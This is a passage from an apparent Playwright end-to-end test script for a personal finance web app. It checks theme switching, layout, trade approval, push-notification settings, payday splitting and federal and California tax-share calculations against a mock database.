        # near-retirement questions are asked once they're within 10 years
        async def put_jake(js):
            await pg.evaluate(f"""() => {{ const S = window.__mockDB(), r = {jake}, d = r.data, y = new Date().getFullYear(); {js}
              r.updated_at = new Date(Date.now() + 3000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}""")
            await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1800); return await pg.inner_text("main")
        low = "d.planAdjust = 0; d.plan.mix = {stocks: 60, 'US stocks': 40, 'World stocks': 20, Bonds: 40}; d.quiz = Object.assign({}, d.quiz, {born: y - 30, income: 'uneven', emergency: 'yes'});"
        home_txt = await put_jake(low + "delete d.keptStocks;")
        assert "Your plan could hold more stocks" in home_txt and "You're at 60% stocks now, and your answers point to 90%" in home_txt, home_txt[:900]
        assert (await pg.evaluate(f"{jake}.data"))["plan"]["mix"]["stocks"] == 60, "stocks must not go up without a yes"
        await pg.locator("#rm0").scroll_into_view_if_needed(); await pg.wait_for_timeout(1500)   # let it fade in
        await pg.locator(".card:has(#rm0)").screenshot(path=os.path.join(HERE, "phone_more_stocks.png"))
        await pg.click("#rm0"); await pg.wait_for_timeout(900)
        await pg.reload(); await pg.wait_for_timeout(1500)
        d = await pg.evaluate(f"{jake}.data")
        assert d["plan"]["mix"]["stocks"] == 60 and d["keptStocks"] == 60 and "could hold more stocks" not in await pg.inner_text("main"), "keeping the plan should stick"
        home_txt = await put_jake("delete d.keptStocks; d.quiz.born = y - 57; delete d.quiz.share; delete d.quiz.pension; d.quiz.income = 'steady';")
        assert "Two more questions" in home_txt, home_txt[:900]
        await pg.click("#rm2"); await pg.wait_for_timeout(400); assert "How much of your total savings" in await pg.inner_text("h1")
        await pg.click('.opt[data-v="half"]'); await pg.wait_for_timeout(400); assert "Social Security" in await pg.inner_text("h1")
        await pg.click('.opt[data-v="half"]'); await pg.wait_for_timeout(500); assert "#plan" in pg.url, pg.url
        await pg.evaluate(f"""(saved) => {{ const S = window.__mockDB(), r = {jake}; r.data = JSON.parse(saved); r.updated_at = new Date(Date.now() + 4000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}""", saved)
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1500)
        # a theme switch cut short flips the theme without a page error (#364): first stopped on purpose, which shows a missing
        # catch every time, then by the window resizing mid-circle, the way a turned phone does it
        n_err, flips = len(errs), []
        for cut in ("skip", 700, 390, 700, 390):
            before = await pg.evaluate("document.documentElement.dataset.theme")
            ran = await pg.evaluate("""cut => { let vt; const real = document.startViewTransition;
                document.startViewTransition = f => vt = real.call(document, f);   // to get hold of the circle
                try { document.querySelector('#appearance').click(); } finally { delete document.startViewTransition; }
                if (vt && cut === 'skip') vt.skipTransition(); return !!vt; }""", cut)
            assert ran, "the theme circle should have started, or this checks nothing"
            if cut != "skip": await pg.set_viewport_size({"width": cut, "height": 844})
            await pg.wait_for_timeout(200); await theme_settled()
            flips.append(before != await pg.evaluate("document.documentElement.dataset.theme"))
        assert all(flips) and len(errs) == n_err, f"theme flips {flips}, new page errors {errs[n_err:]}"
        # five flips leave the other theme on: one more puts it back for the checks below
        await pg.click("#appearance"); await theme_settled()
        # card titles start where their card's text starts, in the app's own font (#426)
        off = await pg.evaluate("""() => [...document.querySelectorAll('#view .card h2.ico')].filter(h => h.offsetWidth).map(h => {
            const c = h.closest('.card'), r = document.createRange(); r.selectNodeContents(h);
            const beside = getComputedStyle(h).float === 'left' ? parseFloat(getComputedStyle(h).marginLeft) : 0, slide = parseFloat(getComputedStyle(h).translate) || 0;   // titles beside their section, and ones still waiting to slide in
            return [h.textContent.trim(), Math.round(r.getBoundingClientRect().left - slide - beside - c.getBoundingClientRect().left - parseFloat(getComputedStyle(c).paddingLeft))]; })""")
        assert len(off) >= 3 and all(abs(x) <= 3 for _, x in off), f"card titles should line up with their card: {off}"
        face = await pg.evaluate("getComputedStyle(document.querySelector('#view .mixReadout th')).fontFamily")
        assert "Figtree" in face.split(",")[0], f"the mix table should use the app's font, not {face}"
        await pg.screenshot(path=os.path.join(HERE, "home.png"), full_page=True)
        # long pages are open sections with a menu that follows; a box means it needs you (#453)
        home_w = pg.viewport_size
        for page, least in (("home", 4), ("goals", 6), ("settings", 5), ("home", 4)):
            await pg.goto(B + "#" + page); await pg.wait_for_selector(f"#view[data-page={page}].openPage > .pageMap", timeout=6000)
            for w in (320, 390, 1280):
                await pg.set_viewport_size({"width": w, "height": 844}); await pg.wait_for_timeout(250)
                look = await pg.evaluate("""() => { const v = document.querySelector('#view'), links = [...v.querySelectorAll('.pageMap [data-to]')];
                    const plain = [...v.querySelectorAll(':scope > .card')].filter(c => !c.matches('.nextAction,.milestone,.beta,.crash,[style*=border-color],a'));
                    return {links: links.length, dead: links.filter(l => !document.getElementById(l.dataset.to)).length, boxed: plain.filter(c => getComputedStyle(c).borderLeftWidth !== '0px').length,
                        maps: v.querySelectorAll('.pageMap').length, wide: document.documentElement.scrollWidth - document.documentElement.clientWidth}; }""")
                assert look["links"] >= least and not look["dead"] and not look["boxed"] and look["maps"] == 1 and look["wide"] <= 1, (page, w, look)
                if page == "settings":   # the picked answer's bounce, held at its biggest, stays on the screen (#459)
                    big = await pg.evaluate("""() => { const opts = [...document.querySelectorAll('#view .opt[aria-pressed=true]')].filter(b => b.offsetParent), held = [];
                        for (const b of opts) { b.style.animation = 'none'; b.offsetWidth; b.style.animation = '';
                            for (const a of b.getAnimations()) if (a.animationName) { a.pause(); a.currentTime = a.effect.getTiming().duration / 2; held.push(a); } }
                        const D = document.documentElement, out = {held: held.length, wide: D.scrollWidth - D.clientWidth}; held.forEach(a => a.finish()); return out; }""")
                    assert big["held"] >= 1 and big["wide"] <= 0, ("picked answer", w, big)
        await pg.set_viewport_size(home_w)
        # A purchase check uses only typed cash. Try both screen sizes and themes.
        await pg.wait_for_selector("html:not([data-nav])", state="attached")
        for width in (320, 1280):
            await pg.set_viewport_size({"width": width, "height": 844})
            if width == 1280:
                await pg.click("#appearance")
            await pg.click(".purchaseLaunch")
            assert await pg.input_value("#buy-cash") == ""
            for field, value in zip(["price","cash","bills","tax","reserve","late"], ["600","$1,700.00","550","200","250","180"]):
                await pg.fill("#buy-"+field, value)
            submit = pg.locator(".purchaseCheck button[type=submit]")
            await submit.click()
            assert await pg.inner_text(".buySummary h3") == "$100.00 left"
            assert "$80.00 short" in await pg.inner_text(".buyDelay")
            assert await pg.evaluate("() => { const d = document.querySelector('.purchaseCheck'); return d.scrollWidth <= d.clientWidth + 1 }")
            await pg.locator(".purchaseCheck").screenshot(path=os.path.join(HERE, f"purchase_{width}.png"))
            await pg.click(".purchaseCheck section button")
            assert await pg.input_value("#buy-cash") == "$1,700.00"
            for invalid in ["", "0", "-20", "1,23", "2.555", "1e6", "1000000000"]:
                await pg.fill("#buy-price", invalid)
                await submit.click()
                assert await pg.get_attribute("#buy-price","aria-invalid") == "true"
            await pg.fill("#buy-late", "")
            for price, expected in [("699.99","$0.01 left"),("700","$0.00 left"),("700.01","$0.01 short")]:
                await pg.fill("#buy-price",price)
                await submit.click()
                assert await pg.inner_text(".buySummary h3") == expected
                assert await pg.locator(".buyDelay").count() == 0
                await pg.click(".purchaseCheck section button")
            await pg.fill("#buy-cash","900")
            await submit.click()
            assert "Even without buying" in await pg.inner_text(".buySummary")
            await pg.keyboard.press("Escape")
            await pg.wait_for_selector(".purchaseCheck", state="detached")
        await pg.click("#appearance")
        await pg.set_viewport_size({"width":390,"height":844})
        await pg.wait_for_timeout(4500)
        print("SEEN:", await pg.evaluate("window.__mockDB().alerts.map(a=>a.title+':'+a.seen).join(', ')"))
        await pg.goto(B+"#activity"); await pg.wait_for_timeout(500); print("ACTIVITY:", (await pg.inner_text("main"))[:160].replace("\n"," | "))
        await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        gap = await pg.evaluate("() => { const c = document.querySelector('.nextAction.awaiting'); return c.querySelector('h2').getBoundingClientRect().top - c.getBoundingClientRect().top; }")
        assert gap >= 40, f"the slanted edge cuts off 'Trades to review' ({gap}px)"
        pad = await pg.evaluate("() => [...document.querySelectorAll('.homeDetail > summary')].map(e => parseFloat(getComputedStyle(e).paddingLeft))")
        assert pad and min(pad) >= 20, f"the arrow sits on top of a fold-out title {pad}"
        await pg.goto(B+"#approve"); await pg.wait_for_timeout(500)
        assert await pg.title() == "Trades to review · Ellesmont", await pg.title()
        # two quick taps while the first is still on its way: one answer (#245)
        answers = "window.__mockDB().commands.filter(c => ['approve', 'reject'].includes(c.action)).length"
        before = await pg.evaluate(answers)
        # checked in the same step as the taps: on a slow run the answer can arrive and the page move on before a later check
        off = await pg.evaluate("() => { window.__slow = 300; const y = document.querySelector('#ya'), n = document.querySelector('#na'); y.click(); y.click(); n.click(); return y.disabled && n.disabled; }")
        assert off, "both buttons should be off while the answer is on its way"
        await pg.wait_for_timeout(900); await pg.evaluate("window.__slow = 0")
        assert await pg.evaluate(answers) == before + 1, "tapping Approve twice should send one answer"
        print("APPROVE TOAST:", await pg.evaluate("[...document.querySelectorAll('.toast')].map(t=>t.textContent).join(' / ')"))
        await pg.goto(B+"#home"); await pg.wait_for_timeout(700)
        assert await pg.locator('a[href="#approve"]').count() == 0, "Review trades button should go away after approving"
        print("AFTER APPROVE:", (await pg.inner_text("main"))[:220].replace("\n"," | "))
        await pg.set_viewport_size({"width": 390, "height": 844})
        for shot in ("home", "activity", "goals", "settings", "documents"):
            await pg.goto(B+"#"+shot); await pg.wait_for_timeout(600)
            await pg.screenshot(path=os.path.join(HERE, f"phone_{shot}.png"), full_page=True)
        # phone notifications (#53): switching on saves the choice and shows the kinds; the home-screen guide opens
        # (test browsers always report notifications as blocked, so this page acts like a phone that said yes)
        await pg.goto(B+"#home"); await pg.wait_for_timeout(300)
        await pg.evaluate("Object.defineProperty(Notification, 'permission', {get: () => 'granted'}); Notification.requestPermission = async () => 'granted'")
        # the sending key is set now, so the page also acts like a phone whose push service accepts the subscription
        await pg.evaluate("""() => { let sub = null; const fake = {endpoint: 'https://push.example/test-phone', options: {}, toJSON() { return {endpoint: this.endpoint, keys: {p256dh: 'p256', auth: 'auth'}}; }, unsubscribe: async () => { sub = null; return true; }};
            const reg = {pushManager: {getSubscription: async () => sub, subscribe: async () => (sub = fake)}};
            Object.defineProperty(navigator, 'serviceWorker', {get: () => ({ready: Promise.resolve(reg), getRegistration: async () => reg})}); }""")
        await pg.goto(B+"#settings"); await pg.wait_for_timeout(500)
        assert "Phone notifications" in await pg.inner_text("main")
        assert "proposed trades" in await pg.inner_text('[data-c="suggest"]')
        assert await pg.is_visible("#cap") and await pg.is_hidden("#keep")
        await pg.wait_for_selector("html:not([data-nav])", state="attached")
        await pg.click("details.settingHelp:has(#keep) > summary")
        await pg.wait_for_selector("details.settingHelp[open] #keep", state="visible")
        assert await pg.is_visible("#keep")
        await pg.click("#pn"); await pg.wait_for_timeout(700)
        assert await pg.locator("[data-pk]").count() == 6, "switching notifications on should show the 6 kinds"
        assert "test-phone" in await pg.evaluate("JSON.stringify(window.__mockDB().client_data)"), "the phone's address should be saved for the bot"
        assert "Almost ready" not in await pg.inner_text("#pushbox"), "with the sending key set, it shouldn't say it's still being set up"
        await pg.click('[data-pk="pushTraded"]'); await pg.wait_for_timeout(700)
        assert await pg.evaluate("window.__mockDB().client_data.some(r => r.data && r.data.settings && r.data.settings.pushTraded === false)"), "turning a kind off should be saved"
        # the test button asks the bot for a real notification and shows what happened on each device
        await pg.click("#ptest"); await pg.wait_for_timeout(800)
        assert await pg.evaluate("window.__mockDB().commands.some(c => c.portfolio_id === '_push_test' && c.status === 'pending')"), "the test should go through the bot"
        await pg.evaluate("() => { const S = window.__mockDB(), c = S.commands.find(c => c.portfolio_id === '_push_test'); c.status = 'done'; c.result = 'iPhone: sent'; localStorage.setItem('MOCKDB', JSON.stringify(S)); }")
        await pg.wait_for_timeout(4800)
        assert "Done: iPhone: sent" in await pg.inner_text("#ptestres"), await pg.inner_text("#ptestres")
        await pg.screenshot(path=os.path.join(HERE, "phone_settings_push.png"), full_page=True)
        # Payday Split (#PAYDAY): a $1,200 job with no tax taken out splits 30/10-or-5/15, adds the investing part as
        # practice money through the bot, and the tax set aside shows for the next estimated tax date
        await pg.goto(B+"#payday"); await pg.wait_for_timeout(400)
        assert "Split a payment" in await pg.inner_text("main")
        # Retired side-job links go through normal Plan routing, even for a saved subpage.
        assert not await pg.locator('.earnDoor, a[href^="#earn"]').count()
        for bookmark in ("#earn", "#earn/wash", "#earn/plus"):
            await pg.goto(B+bookmark)
            await pg.wait_for_selector('#tabs a[href="#goals"][aria-current]')
            await pg.wait_for_selector('#wamt')
            assert not await pg.locator('.earnApp, a[href^="#earn"]').count()
            assert "Express wash" not in await pg.inner_text("main")
            await pg.goto(B+"#payday")
            await pg.wait_for_selector("#pda")
        await pg.wait_for_selector("html:not([data-nav])", state="attached")
        await pg.click("#payPlanner summary")
        await pg.fill("#ppCash", "100"); await pg.fill("#plannerBill-rent", "150"); await pg.fill("#due-rent", "8")
        assert "No bills selected" in await pg.inner_text("#ppResult")
        await pg.select_option("#ppDelay", "14")
        assert "$50.00 uncovered" in await pg.inner_text("#ppResult")
        assert await pg.input_value("#pda") == ""
        await pg.click("#payPlanner summary")
        await pg.click("#pdStart")
        await pg.wait_for_selector("#pde-rent:focus")
        assert await pg.evaluate("document.querySelector('#pdess').open && document.activeElement.id === 'pde-rent'")
        await pg.click("#pdess > summary")
        # Tax share estimate (#230 step 1): the brackets reproduce every amount printed in the source tables (IRS Rev. Proc.
        # 2025-32 and 2026-35, FTB Tax News Oct 2026; the FTB rounds each line, so 2 cents of slack), and whole estimates
        # match cases checked by hand and by a separate calculation (Dec 16, 2026)
        assert await pg.evaluate("document.querySelector('#pdest').open"), "the first visit should offer to work out the tax share"
        bad = await pg.evaluate("""() => {
          const T = taxTables(), bad = [], printed = {
            fed: {2026: {single: [1240, 5800, 17966, 41024, 58448, 192979.25], joint: [2480, 11600, 35932, 82048, 116896, 206583.5], head: [1770, 7740, 16155, 39207, 56631, 191171]},
                  2027: {single: [1280, 5987, 18549, 42357, 60349, 199237.75], joint: [2560, 11974, 37098, 84714, 120698, 213290.5], head: [1825, 7993, 16672, 40480, 58480, 197360]}},
            ca: {single: [114.56, 428.58, 1056.74, 2054.96, 3310.88, 32039.70, 39951.95, 74675.27], joint: [229.12, 857.16, 2113.48, 4109.92, 6621.76, 64079.39, 79903.90, 149350.54],
                 head: [229.27, 857.05, 1485.13, 2483.29, 3739.45, 42802.15, 53563.49, 100786.98]}};
          for (const y of [2026, 2027]) for (const s of ["single", "joint", "head"]) T.fed[y].fed[s].slice(0, -1).forEach(([hi], i) => { const v = bracketTax(T.fed[y].fed[s], hi); if (Math.abs(v - printed.fed[y][s][i]) > 0.02) bad.push(`${y} ${s} at ${hi}: ${v}`); });
          for (const s of ["single", "joint", "head"]) T.ca.sched[s].slice(0, -1).forEach(([hi], i) => { const v = bracketTax(T.ca.sched[s], hi); if (Math.abs(v - printed.ca[s][i]) > 0.02) bad.push(`CA ${s} at ${hi}: ${v}`); });
          const cases = [
            [["single", "none", 40000, 0, 2026], 14.1296, 4.4378, 0, 18.5673, 19], [["single", "ca", 60000, 30000, 2026], 14.1295, 10.2733, 5.6287, 30.0315, 30],
            [["joint", "ca", 120000, 0, 2027], 14.1295, 5.8391, 2.4612, 22.4299, 22], [["single", "other", 250000, 0, 2026], 11.9405, 14.6035, 0, 26.544, 27],
            [["single", "none", 200, 0, 2026], 0, 0, 0, 0, 0], [["single", "ca", 20000, 190000, 2026], 3.0593, 18.9429, 9.1755, 31.1777, 31],
            [["head", "ca", 75000, 0, 2026], 14.1295, 5.3586, 1.334, 20.8221, 21], [["joint", "none", 300000, 250000, 2027], 11.4577, 22.3049, 0, 33.7626, 34]];
          for (const [[status, state, se, w2, year], ...want] of cases) { const r = taxShare({status, state, se, w2, year});
            ["se", "fed", "state", "total", "pct"].forEach((k, i) => { if (Math.abs(r[k] - want[i]) > 0.001) bad.push(`${status} ${state} ${se}/${w2} ${year} ${k}: ${r[k]} vs ${want[i]}`); }); }
          const later = taxShare({status: "single", state: "ca", se: 40000, year: 2031});
          if (later.year !== 2027 || later.caYear !== 2026) bad.push("a later year should use the newest tables");
          if ([["TX", "none"], ["Washington", "none"], ["Washington DC", "other"], ["california", "ca"], ["New York", "other"]].some(([st, k]) => stateKind(st) !== k)) bad.push("stateKind");
          return bad;
        }""")
        assert bad == [], bad
        # no tax on tips (#286 part 1): 11 made-up people against a separate calculation written from the form lines
        # (Schedule SE, Schedule 1-A lines 9-15, Form 8995 line 11, the 2026/2027 rate schedules; the calculation is in
        # the PR description). [[status, profit, job pay, tips, year], yearly tax this work adds, tips deduction]. California is
        # the same with or without tips (it doesn't conform).
        bad = await pg.evaluate("""(cases) => { const bad = [];
          for (const [[status, se, w2, tips, year], dollars, ded] of cases) { const r = taxShare({status, state: "none", se, w2, tips, year});
            if (Math.abs(r.dollars - dollars) > 0.02 || Math.abs(r.tipsDed - ded) > 0.02) bad.push(`${status} ${se}/${w2} tips ${tips} ${year}: ${r.dollars} / ${r.tipsDed}`); }
          const ca = t => taxShare({status: "single", state: "ca", se: 60000, tips: t, year: 2026}).state;
          if (ca(0) !== ca(20000)) bad.push("California tax shouldn't change with tips");
          if (taxShare({status: "single", state: "none", se: 40000, tips: 15000, year: 2029}).tipsDed !== 0) bad.push("the deduction ends after 2028");
          return bad; }""", [
            [["single", 40000, 0, 0, 2026], 7426.93, 0.00],
            [["single", 40000, 0, 15000, 2026], 6137.75, 15000.00],
            [["single", 40000, 0, 25000, 2026], 5651.82, 25000.00],
            [["single", 40000, 0, 30000, 2026], 5651.82, 25000.00],
            [["joint", 120000, 0, 25000, 2027], 21562.40, 25000.00],
            [["single", 170000, 0, 25000, 2026], 39428.05, 24300.00],
            [["single", 100000, 100000, 20000, 2026], 27642.76, 15700.00],
            [["head", 30000, 0, 10000, 2026], 4238.86, 10000.00],
            [["joint", 50000, 260000, 25000, 2026], 11717.33, 24400.00],
            [["single", 5000, 0, 8000, 2026], 706.48, 4646.76],
            [["single", 300000, 0, 25000, 2026], 85615.51, 11600.00]])
        assert bad == [], bad
        # child tax credit (#286 part 2): 10 made-up families against a separate calculation from the 2026 Schedule 8812 lines
        # (credit, $50 per $1,000 phase-out, only against income tax, refundable part up to $1,700 or 15% of earned income
        # over $2,500; 2027: $2,300 and $1,800). [[status, profit, job pay, tips, year, children], yearly tax this work adds]
        bad = await pg.evaluate("""(cases) => { const bad = [];
          for (const [[status, se, w2, tips, year, kids], dollars] of cases) { const r = taxShare({status, state: "none", se, w2, tips, kids, year});
            if (Math.abs(r.dollars - dollars) > 0.02) bad.push(`${status} ${se}/${w2} tips ${tips} ${year} kids ${kids}: ${r.dollars}`); }
          return bad; }""", [
            [["head", 40000, 0, 0, 2026, 2], 2293.75],
            [["head", 40000, 0, 0, 2026, 0], 6693.75],
            [["joint", 20000, 60000, 0, 2026, 2], 4610.27],
            [["joint", 15000, 0, 0, 2026, 3], 403.39],
            [["single", 210000, 0, 0, 2026, 1], 53392.71],
            [["joint", 80000, 360000, 0, 2027, 2], 27993.41],
            [["head", 60000, 30000, 10000, 2027, 1], 12607.30],
            [["joint", 120000, 0, 25000, 2026, 4], 12874.40],
            [["single", 3000, 0, 0, 2026, 1], 380.68],
            [["head", 25000, 20000, 0, 2026, 2], 3284.09]])
        assert bad == [], bad
        # no-penalty target (#230 step 2): a quarter of last year's federal tax (110% over $150,000 AGI) minus withholding,
        # California 30/40/0/30 (IRS Pub 505, FTB 540-ES, checked Dec 16, 2026)
        bad = await pg.evaluate("""() => { const bad = [], eq = (a, b, what) => { if (Math.abs(a - b) > 0.005) bad.push(`${what}: ${a} vs ${b}`); };
          const sf = {fed: 8000, fedHigh: false, fedWh: 2000, ca: 1000, caHigh: false, caWh: 0};
          [[1500, 300], [1500, 400], [1500, 0], [1500, 300]].forEach(([f, c], i) => { const h = safeHarbor(sf, i); eq(h.fed, f, `fed ${i}`); eq(h.ca, c, `ca ${i}`); eq(h.total, f + c, `total ${i}`); });
          eq(safeHarbor({fed: 8000, fedHigh: true, fedWh: 2000}, 0).fed, 1700, "110% rule");
          eq(safeHarbor({fed: 5000, fedWh: 6000}, 1).total, 0, "withholding covers it");
          eq(safeHarbor({ca: 2000, caHigh: true, caWh: 200}, 1).ca, 800, "California 110% and 40%");
          [["2026-04-15", 0], ["2026-06-15", 1], ["2026-09-15", 2], ["2027-01-19", 3]].forEach(([due, i]) => eq(taxPeriod({due}), i, `period ${due}`));
          // steady paycheck (#230 step 3): essentials pace by today, and money taken out of the cushion
          eq(essentialsTotal({rent: 1500, util: 200, fuel: 300, phone: 100, food: 900}), 3000, "essentials");
          const L = leanCheck({ess: {rent: 3100}, log: [{d: "2026-12-03", spend: 500}, {d: "2026-11-30", spend: 9999}]}, "2026-12-15", 400);
          eq(L.pace, 1500, "pace"); eq(L.mtd, 900, "month so far"); eq(L.short, 600, "short");
          // money already taken from the cushion this month counts, so the next payment doesn't ask for it again
          const L2 = leanCheck({ess: {rent: 3100}, log: [{d: "2026-12-03", spend: 500, out: 450}, {d: "2026-11-30", spend: 9999, out: 9999}]}, "2026-12-15", 400);
          eq(L2.mtd, 900, "taking from the cushion isn't pay"); eq(L2.drawn, 450, "taken this month"); eq(L2.short, 150, "short after taking some");
          const n0 = new Date(), t0 = `${n0.getFullYear()}-${String(n0.getMonth() + 1).padStart(2, "0")}-${String(n0.getDate()).padStart(2, "0")}`;
          if (!homePay({ess: {rent: 3100}, log: []}, 100).lean || homePay({ess: {rent: 3100}, log: [{d: t0, spend: 0, out: 5000}]}, 100).lean) bad.push("Home should count what was taken from the cushion this month");
          if (leanCheck({}, "2026-12-15", 0) !== null) bad.push("no essentials, no check");
          eq(paySums({cushStart: 100, log: [{d: "2026-12-01", cush: 50, out: 30}]}, "2026-12-15").cush, 120, "cushion after taking some out");
          // where the money came from, and past due dates (#230 steps 5 and 6)
          const Y = payYear({log: [{d: "2026-03-01", amt: 100, src: "tips"}, {d: "2026-05-01", amt: 300, src: "app", cost: 40.5}, {d: "2026-06-01", amt: 50}, {d: "2026-07-01", amt: 25, src: "tips"}, {d: "2025-12-31", amt: 999, src: "job", cost: 9}]}, 2026);
          eq(Y.total, 475, "year total"); eq(Y.n, 4, "year count"); eq(Y.cost, 40.5, "work expenses in the year");
          if (JSON.stringify(Y.by) !== JSON.stringify([["app", 300, 1], ["tips", 125, 2], ["", 50, 1]])) bad.push("by source " + JSON.stringify(Y.by));
          if (srcName("app") !== "App work (rides, delivery)" || srcName(undefined) !== "Not tagged") bad.push("source names");
          const P = payPast({log: [{d: "2026-07-10", tax: 300}, {d: "2026-08-01", tax: 200}, {d: "2026-04-20", tax: 100}], paid: {"2026-09-15": "2026-09-10"}, paidAmt: {"2026-09-15": 450}}, "2026-12-16");
          if (P.map(p => p.due).join() !== "2026-09-15,2026-06-15") bad.push("past dates " + P.map(p => p.due).join());
          else { eq(P[0].aside, 500, "set aside"); eq(P[0].paidAmt, 450, "paid"); eq(P[0].left, 50, "left over"); eq(P[1].aside, 100, "June set aside"); if (P[1].paid) bad.push("June isn't paid"); }
          return bad; }""")
        assert bad == [], bad
        await pg.fill("#pda", "1200"); await pg.fill("#pdc", "10"); await pg.wait_for_timeout(100)
        assert await pg.locator(".pdReview dd").all_text_contents() == ["$360.00","$120.00","$180.00","$540.00"]
        # work expenses (#257): pay with no tax taken out is split after what the job cost, like the homepage example.
        # $1,200 with $300 of expenses at 30/10/15 is $270 taxes, $90 cushion, $135 invest and $405 to spend
        assert await pg.is_visible("#pdcostBox")
        await pg.fill("#pdcost", "300"); await pg.wait_for_timeout(100)
        assert await pg.locator(".pdReview dd").all_text_contents() == ["$300.00","$270.00","$90.00","$135.00","$405.00"]
        assert "$900.00 after $300.00 in expenses." in await pg.inner_text("#pdout") and await pg.inner_text("#pdsp") == "$405.00"
        await pg.fill("#pdcost", "1300"); await pg.wait_for_timeout(100)
        assert "Enter work expenses between zero and the payment amount" in await pg.inner_text("#pdout") and await pg.inner_text("#pdsp") == "—", "expenses can't be more than the payment"
        await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(400)
        assert "between zero and the payment amount" in await pg.inner_text(".toast")
        assert not await pg.evaluate("window.__mockDB().client_data.some(r => (((r.data.settings || {}).payday || {}).log || []).length)"), "too much in expenses shouldn't save"
        await pg.click('[name="pdw"][value="yes"]'); await pg.wait_for_timeout(100)
        assert await pg.is_hidden("#pdcostBox"), "a paycheck with taxes taken out doesn't ask for work expenses"
        assert await pg.locator(".pdReview dd").all_text_contents() == ["$0.00","$120.00","$180.00","$900.00"], "a hidden expenses box shouldn't change the split"
        await pg.click('[name="pdw"][value="no"]'); await pg.fill("#pdcost", ""); await pg.wait_for_timeout(100)
        assert await pg.locator(".pdReview dd").all_text_contents() == ["$360.00","$120.00","$180.00","$540.00"]
        assert await pg.is_hidden("#pdGuide")
        assert await pg.evaluate("document.querySelector('#pdout').compareDocumentPosition(document.querySelector('#pdest')) & 4")
        out = await pg.inner_text("#pdout")
        await pg.click(".purchaseLaunch")
        assert await pg.input_value("#buy-price") == ""
        await pg.click(".buyClose")
        assert await pg.input_value("#pda") == "1200" and await pg.inner_text("#pdout") == out
        assert "$360.00" in out and "$120.00" in out and "$180.00" in out and "$540.00" in out, out
        # polish (Dec 18): the bar slides to new amounts instead of jumping; "Yours to spend" sits in a box like its neighbors
        await pg.fill("#pdt", "35"); await pg.wait_for_timeout(40)
        assert await pg.evaluate("document.getAnimations().filter(a => a.effect && a.effect.target && a.effect.target.closest && a.effect.target.closest('.pdbar')).length") >= 1, "the split bar should slide to the new amounts"
        await pg.fill("#pdt", "30"); await pg.wait_for_timeout(400)
        assert await pg.evaluate("getComputedStyle(document.querySelector('#pdsp')).minHeight") == "46px" and await pg.evaluate("getComputedStyle(document.querySelector('#pdf fieldset.fq')).marginTop") == "16px"
        # #281: saying when new money gets invested (Mon 9 AM, Tue 5 AM, Wed 2 PM, Fri 2 PM, Sat 10 AM Pacific)
        ni = await pg.evaluate("""() => ['2026-12-14T17:00:00Z', '2026-12-15T13:00:00Z', '2026-12-16T22:00:00Z', '2026-12-18T22:00:00Z', '2026-12-19T18:00:00Z']
            .map(t => nextInvest(new Date(t)))""")
        assert ni == ["today, usually around noon Pacific", "this morning, usually soon after 7:15 AM Pacific",
                      "tomorrow morning, usually soon after 7:15 AM Pacific", "Monday morning, usually soon after 7:15 AM Pacific",
                      "Monday morning, usually soon after 7:15 AM Pacific"], ni
        await pg.fill("#pdt", "60"); await pg.fill("#pdi", "40"); await pg.wait_for_timeout(100)
        assert "adds up to 110%" in await pg.inner_text("#pdout"), "over 100% should be explained"
        await pg.fill("#pdt", "30"); await pg.fill("#pdi", "15"); await pg.select_option("#pdsrc", "tips")
        await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(900)
        assert await pg.evaluate("window.__mockDB().commands.some(c => c.action === 'add_cash' && c.value === '180.00' && c.status === 'pending')"), "the investing part should go to the bot as practice money"
        assert await pg.evaluate("window.__mockDB().client_data.some(r => ((r.data.settings || {}).payday || {}).log && r.data.settings.payday.log[0].tax === 360)"), "the split should be saved"
        t = await pg.inner_text("#pdtax")
        assert "$360.00" in t, t
        # "Pay this now" (#274): the tax year (the January 15 payment is LAST year's, even in January), what's set aside split
        # between the IRS and California by what each asks for that date (nothing for California in September), and no
        # state step without state income tax. Then the walkthrough itself: the year, the IRS choices, fixed .gov links,
        # Copy, and the confirmation number kept with the date.
        pn = await pg.evaluate("""() => {
          const est = {status: "single", state: "ca", se: 60000, w2: 0, y: 2026}, at = (due, from, to) => ({t: {due, from, to}, tax: 1000});
          const jan = at("2027-01-15", "2026-09-01", "2026-12-31"), apr = at("2027-04-15", "2027-01-01", "2027-03-31"), jun = at("2026-06-15", "2026-04-01", "2026-05-31"), sep = at("2026-09-15", "2026-06-01", "2026-08-31");
          return {r: taxShare({status: "single", state: "ca", se: 60000, w2: 0, year: 2026}), jan: payNow({est}, jan, "ca"), apr: payNow({est: Object.assign({}, est, {y: 2027})}, apr, "ca"),
            jun: payNow({est}, jun, "ca"), sep: payNow({est}, sep, "ca"), none: payNow({}, jan, "none"), other: payNow({est: {state: "other"}}, jan, "other"),
            safe: payNow({safe: {y: 2026, fed: 8000, fedWh: 2000, ca: 1000}}, jun, "ca"), oldSafe: payNow({safe: {y: 2025, fed: 8000, ca: 1000}}, jun, "ca")}; }""")
        F = (pn["r"]["se"] + pn["r"]["fed"]) / 4
        for k, ca_pct in (("jan", .3), ("jun", .4)):
            C = pn["r"]["state"] * ca_pct
            assert abs(pn[k]["st"] - 1000 * C / (F + C)) <= .01 and abs(pn[k]["fed"] + pn[k]["st"] - 1000) <= .005 and pn[k]["how"] == "est", (k, pn[k])
        assert [pn[k]["year"] for k in ("jan", "apr", "jun", "sep")] == [2026, 2027, 2026, 2026], "the January 15 payment is for the year before"
        assert (pn["sep"]["fed"], pn["sep"]["st"]) == (1000, 0) and (pn["none"]["fed"], pn["none"]["st"]) == (1000, 0) and (pn["other"]["fed"], pn["other"]["st"]) == (1000, 0)
        assert (pn["safe"]["fed"], pn["safe"]["st"], pn["safe"]["how"]) == (789.47, 210.53, "safe"), pn["safe"]   # June: IRS $1,500 and California $400 due
        assert pn["oldSafe"]["how"] == "" and pn["oldSafe"]["st"] == 0, "last year's target isn't used for a new year"
        await ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin=B.rstrip("/"))
        await pg.click("#pdpaynow > summary"); await pg.wait_for_timeout(400)
        yr = await pg.evaluate("taxDue().from.slice(0, 4)")
        t = await pg.inner_text("#pdpaynow")
